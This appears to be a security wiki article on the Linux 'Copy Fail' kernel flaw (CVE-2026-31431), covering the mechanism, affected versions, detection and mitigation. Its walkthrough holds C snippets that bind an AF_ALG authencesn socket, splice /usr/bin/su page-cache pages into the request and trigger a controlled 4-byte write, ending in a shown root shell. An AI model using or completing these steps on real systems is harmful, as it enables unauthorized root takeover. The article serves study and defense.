# AF_ALG page-cache write Copy Fail (CVE-2026-31431)

> A logic flaw in the kernel `authencesn` AEAD path lets an unprivileged user, via AF_ALG + `splice()`, deposit a deterministic 4-byte write into the page cache of any readable file — corrupting a setuid binary's cached pages to gain root.

## Mechanism

!!! note "Why an AEAD scratch write lands in the page cache"
    Linux exposes its crypto algorithms to userspace through **AF_ALG**
    sockets (`algif_aead` for AEAD ciphers). An AEAD request has an
    output region whose contractual size is `assoclen + cryptlen + taglen`
    — the kernel is supposed to write only inside that destination
    scatter-gather list (`req->dst`).

    Two facts combine into the bug:

    1. A 2017 optimization (commit `72548b093ee3`) made `algif_aead`
       operate **in place** by setting `req->src = req->dst` and chaining
       the tag pages onto the scatterlist with `sg_chain()`.
    2. The `authencesn(...)` template — which supports IPsec Extended
       Sequence Numbers — performs a **deterministic 4-byte write at
       offset `assoclen + cryptlen`** as scratch space, to rearrange the
       ESN field. It assumes those 4 bytes sit inside slack of its own
       output buffer.

    The violated invariant is *"the AEAD output never extends beyond the
    caller's destination buffer."* When `splice()` is used to feed
    **page-cache pages of a file** into the request, those pages become
    part of the chained destination scatterlist. The `authencesn` scratch
    write then lands at a controlled offset **inside a page-cache page of
    a file the attacker only has read access to** — bypassing file
    permissions entirely. The 4 deposited bytes are attacker-controlled
    (they come from the AAD region of the request).

    Because the page cache holds the in-memory image of executables,
    corrupting the cached pages of a **setuid-root binary** (e.g.
    `/usr/bin/su`) changes the code that runs with root privilege the next
    time it executes — without ever writing to disk. Unlike Dirty Pipe or
    most UAFs, this is a **straight-line logic flaw with no race**, so it
    fires reliably across distributions. It is conceptually adjacent to
    [Dirty Pipe](dirty-pipe-page-cache-write.md): both turn a read-only
    file's page cache into a writable target, differing only in the
    primitive that performs the write.

## Walkthrough

The public PoC (reported as a ~732-byte Python script) chains three
primitives. The structure below is conceptual; it is for authorized
research on systems you own.

### 1. Bind an AF_ALG AEAD socket to authencesn

```c
int tfm = socket(AF_ALG, SOCK_SEQPACKET, 0);
struct sockaddr_alg sa = {
    .salg_family = AF_ALG,
    .salg_type   = "aead",
    .salg_name   = "authencesn(hmac(sha256),cbc(aes))",
};
bind(tfm, (struct sockaddr *)&sa, sizeof(sa));

// set a key, then accept an operation socket
setsockopt(tfm, SOL_ALG, ALG_SET_KEY, key, keylen);
int op = accept(tfm, NULL, NULL);
```

### 2. Splice target page-cache pages into the destination

Open the victim setuid binary read-only and `splice()` its page-cache
pages into the AEAD operation's pipeline, so they become part of the
in-place src/dst scatterlist:

```c
int f = open("/usr/bin/su", O_RDONLY);
int p[2]; pipe(p);
// load the page-cache page(s) at the target file offset into the pipe...
splice(f, &target_off, p[1], NULL, PAGE_SIZE, 0);
// ...then splice the pipe into the AF_ALG op socket as request data
splice(p[0], NULL, op, NULL, PAGE_SIZE, SPLICE_F_MORE);
```

### 3. Trigger the scratch write with controlled bytes

Issue the AEAD operation. The 4 bytes deposited by the `authencesn`
scratch write at offset `assoclen + cryptlen` are taken from the AAD —
in the analysis, "AAD bytes 4-7 supply the 4-byte value the authencesn
scratch write will deposit into the target page":

```c
// sendmsg() carries control data: ALG_SET_OP (encrypt), ALG_SET_AEAD_ASSOCLEN
// with AAD whose bytes 4..7 are the 4 bytes to plant into the page-cache page.
sendmsg(op, &msg /* with cmsg ALG_SET_OP + ALG_SET_AEAD_ASSOCLEN + AAD */, 0);
recvmsg(op, &out_msg, 0);   // forces the out-of-bounds 4-byte write
```

### 4. Result

The chosen 4 bytes are now resident in the cached page of `/usr/bin/su`.
Crafting them to neutralize a privilege-dropping check (or to redirect
into attacker code already mapped) means the next invocation runs with
root:

```
$ su            # runs from the now-corrupted cached page
# id
uid=0(root) gid=0(root) groups=0(root)
```

??? example "Affected / fixed versions (from vendor advisories)"
    - Introduced: in-place optimization commit `72548b093ee3` (2017).
    - Vulnerable ranges reported: Linux 4.14 through 7.0-rc; 6.18.x
      before 6.18.22; 6.19.x before 6.19.12.
    - Fixed: commit series ending `fafe0fa2995a` (early April 2026);
      patched kernels include 7.0, 6.19.12, 6.18.22. Disclosed
      2026-04-29, CVSS 7.8 (local, low-priv, no UI).
    - Distributions affected include Ubuntu 24.04, Amazon Linux 2023,
      RHEL 10.1, SUSE 16 (and most others shipping the module).

## Detection

- AF_ALG `SOCK_SEQPACKET` socket creation from processes outside known
  disk-encryption tooling (`cryptsetup`, `systemd-cryptsetup`, `kcapi-*`)
  is anomalous; vendor Falco/runtime rules key on exactly this.
- Watch for unexpected modification of setuid binary page cache and for
  privilege transitions following AF_ALG + `splice()` activity.

## Mitigation

- Patch to a fixed kernel (7.0, 6.19.12, 6.18.22 or distro backports).
- Interim: blacklist the `algif_aead` module via modprobe, or block
  AF_ALG socket creation with seccomp; disabling
  `CONFIG_CRYPTO_USER_API_AEAD` removes the interface for builds that do
  not need it.

## References

- [Wiz — Copy Fail (CVE-2026-31431) Linux privilege escalation](https://www.wiz.io/blog/copyfail-cve-2026-31431-linux-privilege-escalation-vulnerability)
- [Sysdig — CVE-2026-31431 "Copy Fail" lets local users gain root in seconds](https://www.sysdig.com/blog/cve-2026-31431-copy-fail-linux-kernel-flaw-lets-local-users-gain-root-in-seconds)
- [Microsoft Security Blog — CVE-2026-31431 Copy Fail enables Linux root privilege escalation](https://www.microsoft.com/en-us/security/blog/2026/05/01/cve-2026-31431-copy-fail-vulnerability-enables-linux-root-privilege-escalation/)
